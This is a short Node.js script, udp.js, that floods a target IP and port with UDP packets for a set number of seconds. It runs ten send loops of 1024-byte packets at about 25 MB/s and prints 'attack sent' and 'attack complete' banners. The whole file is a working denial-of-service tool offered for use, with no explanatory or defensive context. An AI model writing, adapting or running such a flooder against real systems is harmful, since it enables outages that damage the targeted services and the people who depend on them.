const udp = require('dgram');
const client = udp.createSocket('udp4');

const args = process.argv.slice(2);

if (args.length !== 3) {
    console.log("\x1b[33mUsage: \x1b[34mnode udp.js <ip> <port> <time>");
    process.exit(1);
}

const ip = args[0];
const port = parseInt(args[1]);
const time = parseInt(args[2]);

const targetSpeedMB = 25;
const thread = 10;
const packetSize = 1024;
const totalBytesPerSec = targetSpeedMB * 1024 * 1024;
const packetsPerSecPerThread = Math.floor(totalBytesPerSec / thread / packetSize);
const delayBetweenPackets = Math.floor(1000 / packetsPerSecPerThread);

const data = Buffer.allocUnsafe(packetSize);
let attacking = true;

console.clear();
console.log(`\x1b[31m> \x1b[32mSUCCESS\n\x1b[31m! \x1b[32mattack \x1b[37msent \x1b[33m${ip}:${port}\n\x1b[31m! \x1b[32mspeed \x1b[37mlimited \x1b[33m${targetSpeedMB}MB/s`);

for (let i = 0; i < thread; i++) {
    (function sendPacket() {
        if (attacking) {
            client.send(data, port, ip, () => {
                setTimeout(sendPacket, delayBetweenPackets);
            });
        }
    })();
}

setTimeout(() => {
    attacking = false;
    client.close();
    console.log("\x1b[32mattack complete");
}, time * 1000);